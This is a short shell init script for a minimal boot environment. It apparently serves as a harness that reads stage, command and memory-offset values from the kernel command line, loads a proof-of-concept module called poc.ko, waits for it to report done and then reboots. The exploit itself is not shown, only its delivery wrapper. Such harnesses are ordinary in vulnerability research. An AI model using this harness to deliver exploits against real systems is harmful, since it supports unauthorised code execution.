#!/bin/sh
export PATH=/bin
mount -t proc proc /proc 2>/dev/null
mount -t sysfs sysfs /sys 2>/dev/null
mount -t devtmpfs devtmpfs /dev 2>/dev/null
echo "poc-init: boot ok"
CL=$(cat /proc/cmdline)
P_STAGE=
P_CMD=
P_OH=
P_OS=
for w in $CL; do
	case "$w" in
		poc.stage=*) P_STAGE=${w#poc.stage=} ;;
		poc.cmd=*) P_CMD=${w#poc.cmd=} ;;
		poc.off_handle=*) P_OH=${w#poc.off_handle=} ;;
		poc.off_sysgot=*) P_OS=${w#poc.off_sysgot=} ;;
	esac
done
echo "poc-init: stage=$P_STAGE cmd=$P_CMD oh=$P_OH os=$P_OS"
if ! insmod /poc.ko stage="$P_STAGE" cmd="$P_CMD" off_handle="$P_OH" off_sysgot="$P_OS"; then
	echo "poc-init: insmod failed"
	reboot -f
	sleep 100
fi
echo "poc-init: module loaded, waiting for status"
i=0
while [ $i -lt 300 ]; do
	s=$(cat /sys/module/poc/parameters/status 2>/dev/null)
	if [ "$s" = "done" ]; then
		break
	fi
	i=$((i + 1))
	sleep 1
done
sleep 3
echo "poc-init: rebooting"
reboot -f
sleep 100
